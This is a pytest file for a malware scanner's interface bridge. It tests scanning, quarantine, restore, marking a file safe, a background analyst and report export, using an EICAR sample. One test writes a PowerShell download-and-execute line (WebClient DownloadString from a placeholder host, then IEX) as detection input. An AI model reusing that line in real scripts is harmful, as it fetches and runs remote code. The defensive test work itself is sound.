"""The JS bridge end to end with a stub window: scan -> detail -> quarantine -> restore."""
import json
import time

import pytest

from api.bridge import Api
from engine.config import load_config


class StubWindow:
    def __init__(self):
        self.events_js = []

    def evaluate_js(self, js):
        self.events_js.append(js)


@pytest.fixture
def api(tmp_path, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    cfg = load_config()
    cfg.raw["paths"]["app_db"] = str(tmp_path / "app.sqlite")
    cfg.raw["paths"]["hash_db"] = str(tmp_path / "h.sqlite")
    cfg.raw["paths"]["vault_dir"] = str(tmp_path / "vault")
    cfg.raw["analyst"]["provider"] = "none"  # a key in .env must not make tests call a real API
    a = Api(cfg)
    a._window = StubWindow()
    return a


def wait_done(api, scan_id, timeout=30):
    t = time.time()
    while time.time() - t < timeout:
        if any("onScanDone" in j and f'"scan_id": {scan_id}' in j for j in api._window.events_js):
            return
        time.sleep(0.05)
    raise TimeoutError


def test_scan_detail_quarantine_restore(api, tmp_path, eicar_file):
    sid = api.scan_files([str(eicar_file)])
    wait_done(api, sid)
    rows = api.get_scan(sid, "needs_action")["rows"]
    assert len(rows) == 1 and rows[0]["verdict"] == "malicious"
    detail = api.get_result(rows[0]["id"])
    assert detail["result"]["verdict"] == "malicious" and detail["analyst_state"] == "off"
    assert detail["result"]["facts"]["strings"]  # captured at scan time for the analyst
    assert detail["result"]["facts"]["family_source"] in ("Known hash", "YARA rule")
    assert detail["result"]["family"]

    out = api.quarantine([rows[0]["id"]])
    assert out["done"] == [rows[0]["id"]] and not eicar_file.exists()
    q = api.list_quarantine()
    assert len(q["items"]) == 1 and q["items"][0]["name"] == "eicar.com"
    assert api.get_result(rows[0]["id"])["quarantined"] == q["items"][0]["id"]
    assert api.get_scan(sid, "all")["rows"][0]["quarantined"] is True

    assert api.restore(q["items"][0]["id"])["path"] == str(eicar_file)
    assert eicar_file.exists() and api.list_quarantine()["items"] == []
    assert api.get_dashboard()["verdicts"]["malicious"] == 1
    assert api.get_history()[0]["id"] == sid


def test_mark_safe(api, tmp_path):
    p = tmp_path / "update.ps1"
    p.write_text("$s=(New-Object Net.WebClient).DownloadString('http://example.invalid')\nIEX $s\n")
    sid = api.scan_files([str(p)])
    wait_done(api, sid)
    rid = api.get_scan(sid, "needs_action")["rows"][0]["id"]
    assert api.mark_safe(rid)
    assert api.get_scan(sid, "needs_action")["rows"][0]["allowed"] is True  # "Quarantine all" skips it
    sid2 = api.scan_files([str(p)])
    wait_done(api, sid2)
    assert api.get_scan(sid2, "all")["rows"][0]["verdict"] == "clean"


def test_analyst_runs_in_background(api, eicar_file):
    from engine.analyst import Analyst

    class P:
        name, model = "fake", "m"

        def complete(self, s, u):
            return json.dumps({"summary": "Test file.", "behaviour": [], "recommendation": "quarantine",
                               "confidence": "high"})
    api._analyst = Analyst(P(), {})
    sid = api.scan_files([str(eicar_file)])
    wait_done(api, sid)
    rid = api.get_scan(sid, "needs_action")["rows"][0]["id"]
    assert api.get_result(rid)["analyst_state"] == "loading"
    t = time.time()
    while not any("onAnalystReady" in j for j in api._window.events_js):
        assert time.time() - t < 10
        time.sleep(0.05)
    d = api.get_result(rid)
    assert d["analyst_state"] == "ready" and d["analyst"]["summary"] == "Test file."


def test_report_export(api, tmp_path, eicar_file):
    from engine.report import write_report
    sid = api.scan_files([str(eicar_file)])
    wait_done(api, sid)
    rows = [json.loads(r["result_json"]) for r in api._store.get_results(sid)]
    h, j = write_report(tmp_path / "r.html", api._store.get_scan(sid), rows, api._engine.status())
    assert "1 threat found" in h.read_text() and json.loads(j.read_text())["results"][0]["verdict"] == "malicious"


def test_failed_analyst_call_is_retried(api, eicar_file):
    from engine.analyst import Analyst

    class Down:
        name, model = "fake", "m"

        def complete(self, s, u):
            raise ConnectionError("503")
    api._analyst = Analyst(Down(), {})
    sid = api.scan_files([str(eicar_file)])
    wait_done(api, sid)
    rid = api.get_scan(sid, "needs_action")["rows"][0]["id"]
    api.get_result(rid)
    t = time.time()
    while api._analyst_running:
        assert time.time() - t < 10
        time.sleep(0.05)
    assert api.get_result(rid)["analyst_state"] == "loading"  # nothing stored, so it asks again
